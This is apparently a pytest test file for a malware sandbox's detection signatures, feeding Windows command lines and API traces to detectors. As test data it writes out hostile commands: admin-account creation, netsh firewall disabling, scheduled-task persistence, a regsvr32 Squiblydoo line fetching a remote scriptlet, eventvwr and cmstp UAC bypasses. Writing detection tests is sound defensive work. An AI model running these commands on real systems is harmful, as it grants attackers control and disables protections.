"""Signatures on a command: blanks, quotes, a path and `.exe` are the sample's choice, and the program does the same."""
from __future__ import annotations

import time

import pytest

from sandboxd.tests.test_sig_system_registry import found, loader  # noqa: F401 - a fixture
from sandboxd.tests.windows_records import HKCU, TEMP, VOLUME, Trace, matched

NET, NETSH = "C:\\Windows\\System32\\net.exe", "C:\\Windows\\System32\\netsh.exe"
MSCFILE = HKCU + "_Classes\\mscfile\\shell\\open\\command"
CONSOLE = '"C:\\Windows\\system32\\mmc.exe" "C:\\Windows\\system32\\eventvwr.msc" '


def commands(tmp_path, *lines, trace=None):
    trace = trace or Trace(direct=True)
    for n, line in enumerate(lines):
        trace._created(100, VOLUME + trace.image, 300 + 4 * n, "C:\\Windows\\System32\\x.exe", line)
        # procmon's record is the kernel's; what the caller asked for is apimon's
        trace.api("CreateProcessInternalW", ["lpApplicationName=0x0", "lpCommandLine=0x1:\"%s\"" % line.replace("\\", "\\\\").replace('"', '\\"'),
                                             "dwCreationFlags=0x0"], ret="0x1")
    results = trace.run(tmp_path)
    assert not results["statistics"]["signature_failures"]
    return matched(results)


COMMANDS = [
    ("adds_admin_user", 'net  localgroup  "Administrators"  bob /add', "net localgroup users bob /add"),
    ("adds_admin_user", f'"{NET}" localgroup administrators bob /add', "net localgroup administrators"),
    ("overwrites_admin_password", 'net.exe  user  "Administrator"  x', "net user bob x"),
    *(("adds_user", f"{net} user {name} Passw0rd /add", f"{net} user {name}") for net, name in (
        ("net", "support"), ("net1", "administrat"), ("net.exe ", '"admin"'), (f'"{NET}"', " mary"))),
    ("adds_user", "net user /add bob x", 'net  user  "Administrator" /add'),
    ("squiblydoo_bypass", "regsvr32 /s /n /i:http://203.0.113.5/a.sct C:\\Windows\\System32\\scrobj.dll", "regsvr32 /s C:\\Windows\\System32\\jscript.dll"),
    ("disables_mappeddrives_autodisconnect", 'net  config  "server"  /autodisconnect:-1', "net config server"),
    ("disables_winfirewall", f"{NETSH} advfirewall set allprofiles state off", f"{NETSH} advfirewall set allprofiles state on"),
    ("disables_winfirewall", f'"{NETSH}"  advfirewall  set  currentprofile  state  off',
     f"{NETSH} advfirewall set allprofiles logging filename C:\\Office\\fw.log"),
    ("disables_winfirewall", "cmd /c netsh.exe firewall set opmode disable", "netsh.exe advfirewall firewall add rule name=x action=allow"),
    ("persistence_autorun_tasks", "schtasks /create /tn x /xml C:\\Users\\u\\t.xml", "schtasks /query /tn x"),
    ("persistence_autorun_tasks", "schtasks.exe /sc onlogon -create /tn x /tr C:\\x.exe", "schtasks /run /tn x"),
    ("Suspicious_Scheduled_Task_Creation_Via_Masqueraded_XML_File", "schtasks /create /tn a.xml /xml C:\\Users\\u\\t.txt",
     'schtasks /create /tn x /xml "C:\\Users\\u\\my t.xml"'),
]


@pytest.mark.parametrize("signature, bad, good", COMMANDS, ids=[f"{row[0]}{n}" for n, row in enumerate(COMMANDS)])
def test_a_command_is_known_however_it_is_written(tmp_path, signature, bad, good):
    assert signature in commands(tmp_path, bad)
    assert signature not in commands(tmp_path, good)


def test_a_long_command_takes_no_longer_than_its_length(tmp_path):
    lines = [word * (200000 // len(word)) for word in ("net user ", "net localgroup ", "netsh advfirewall set ", "schtasks /xml ", "net  ", " ")]
    began = time.monotonic()
    commands(tmp_path, *lines)
    assert time.monotonic() - began < 60


def test_regsvr32_loads_the_script_component_by_its_path(tmp_path):
    def loads(name, image="\\Windows\\System32\\regsvr32.exe"):
        trace = Trace(direct=True, image=image).api("LdrLoadDll", ["DllPath=0x801", "DllCharacteristics=0x0", f'FileName=0x1:"{name}"', "DllHandle=0x7ff812070000"])
        return "regsvr32_squiblydoo_dll_load" in matched(trace.run(tmp_path))
    assert loads("C:\\\\Windows\\\\System32\\\\scrobj.dll") and loads("scrobj.dll")
    # As a script does that registers it anew
    assert not loads("C:\\\\Windows\\\\System32\\\\jscript.dll")
    assert not loads("C:\\\\Windows\\\\System32\\\\scrobj.dll", image="\\Windows\\System32\\wscript.exe")


def eventvwr(tmp_path, command):
    trace = Trace(direct=True, image="\\Windows\\System32\\eventvwr.exe")
    trace.api("RegQueryValueExW", ["hKey=0xb0", f"Key={MSCFILE}", "lpValueName=0x0", "lpReserved=0x0", "lpType=0x0", "lpData=0x1", "lpcbData=0x2"])
    return "uac_bypass_eventvwr" in commands(tmp_path, command, trace=trace)


def test_the_event_viewer_starts_something_that_is_not_its_console(tmp_path):
    assert eventvwr(tmp_path, "cmd.exe /c C:\\Users\\u\\x.exe")
    assert eventvwr(tmp_path, "C:\\Users\\u\\mmc.exe eventvwr.msc")
    # What it does in every Windows where nobody touched it, which matched
    assert not eventvwr(tmp_path, CONSOLE)


def test_the_user_s_own_command_for_consoles(tmp_path):
    assert "uac_bypass_eventvwr" in found(tmp_path, (MSCFILE, "", "C:\\Users\\u\\x.exe"))
    assert "uac_bypass_eventvwr" not in found(tmp_path, (HKCU + "_Classes\\txtfile\\shell\\open\\command", "", "C:\\Users\\u\\x.exe"))


@pytest.mark.parametrize("name, command", [("a.INF", "cmstp.exe /au C:%s\\a.INF" % TEMP), ("a.inf", "cmstp /s /ns  a.inf"), ("a.Inf", 'cmstp /au "A.INF"')])
def test_a_connection_profile_with_commands_of_its_own(tmp_path, name, command):
    def runs(line, text="[x]\r\nRunPreSetupCommands=y\r\n"):
        trace = Trace(direct=True).create("\\??\\C:" + TEMP + "\\" + name).write(VOLUME + TEMP + "\\" + name, buffer=text)
        return "uac_bypass_cmstp" in commands(tmp_path, line, trace=trace)
    assert runs(command)
    assert not runs(command, "[x]\r\nServiceName=y\r\n")
    assert not runs("cmstp /s /ns data.inf")
